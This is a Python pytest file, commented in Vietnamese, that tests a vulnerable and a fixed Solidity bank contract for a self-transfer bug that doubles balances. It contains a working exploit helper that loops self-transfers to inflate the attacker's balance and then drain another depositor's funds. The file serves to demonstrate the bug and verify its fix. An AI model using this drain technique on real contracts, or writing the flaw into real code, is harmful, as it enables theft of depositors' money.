"""
Cặp state/SelfTransferBank (.sol): tự chuyển cho chính mình nhân đôi số dư.
Bối cảnh: alice gửi 10.000 USDC; attacker gửi 1.000 USDC.
Kịch bản: attacker gọi transfer(attacker, số dư) nhiều lần cho tới khi số dư ≥ tiền trong ngân hàng, rồi rút sạch.
  Vuln : attacker rút được 11.000 USDC (lãi 10.000, toàn bộ tiền của alice).
  Fixed: transfer revert "self transfer".
"""
import boa
import pytest

from tests.conftest import E18, MAX_UINT, load_dev

GROUP, EXT = "state", ".sol"


def setup_bank(name, usdc, alice):
    bank = load_dev(GROUP, name + EXT, usdc.address)
    usdc.mint(alice, 10_000 * E18)
    with boa.env.prank(alice):
        usdc.approve(bank.address, MAX_UINT)
        bank.deposit(10_000 * E18)
    return bank


@pytest.fixture(params=["Vuln_SelfTransferBank", "Fixed_SelfTransferBank"])
def bank(request, usdc, alice):
    return setup_bank(request.param, usdc, alice)


def test_normal_usage(bank, usdc, alice, deployer):
    """alice chuyển 4.000 cho deployer; mỗi người rút đúng phần của mình; chuyển quá số dư revert."""
    with boa.env.prank(alice):
        bank.transfer(deployer, 4_000 * E18)
        with boa.reverts("insufficient"):
            bank.transfer(deployer, 6_000 * E18 + 1)
        bank.withdraw(6_000 * E18)
    bank.withdraw(4_000 * E18)
    assert usdc.balanceOf(alice) == 6_000 * E18 and usdc.balanceOf(deployer) == 4_000 * E18


def inflate_and_drain(bank, usdc, attacker):
    usdc.mint(attacker, 1_000 * E18)
    with boa.env.prank(attacker):
        usdc.approve(bank.address, MAX_UINT)
        bank.deposit(1_000 * E18)
        while bank.balanceOf(attacker) < usdc.balanceOf(bank.address):
            bank.transfer(attacker, bank.balanceOf(attacker))
        bank.withdraw(usdc.balanceOf(bank.address))
    return usdc.balanceOf(attacker) - 1_000 * E18


def test_exploit_vuln(usdc, alice, attacker):
    bank = setup_bank("Vuln_SelfTransferBank", usdc, alice)
    assert inflate_and_drain(bank, usdc, attacker) == 10_000 * E18


def test_exploit_fixed(usdc, alice, attacker):
    bank = setup_bank("Fixed_SelfTransferBank", usdc, alice)
    with boa.reverts("self transfer"):
        inflate_and_drain(bank, usdc, attacker)
